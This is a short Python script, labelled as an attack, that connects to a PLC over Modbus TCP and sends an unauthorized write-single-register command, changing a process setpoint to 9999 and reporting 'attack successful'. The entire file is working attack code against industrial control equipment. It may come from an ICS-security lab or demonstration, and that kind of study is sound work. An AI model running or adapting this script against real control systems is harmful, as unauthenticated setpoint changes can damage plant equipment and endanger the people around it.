#!/usr/bin/env python3
"""ATTACK - unauthorized Modbus write (FC6, write single register)."""
from pymodbus.client import ModbusTcpClient

PLC = "192.168.40.10"
c = ModbusTcpClient(PLC, port=502, timeout=3)

if not c.connect():
    print(f"[!] Could not connect to PLC {PLC}:502")
    raise SystemExit(1)

print(f"[+] Connected to PLC {PLC}:502 - attempting write (FC6)...")
# write_register = function code 0x06 - unauthorized setpoint change
r = c.write_register(address=1, value=9999, slave=1)
if r.isError():
    print(f"[!] Error response: {r}")
else:
    print("[!!!] Setpoint changed to 9999 (attack successful)")

c.close()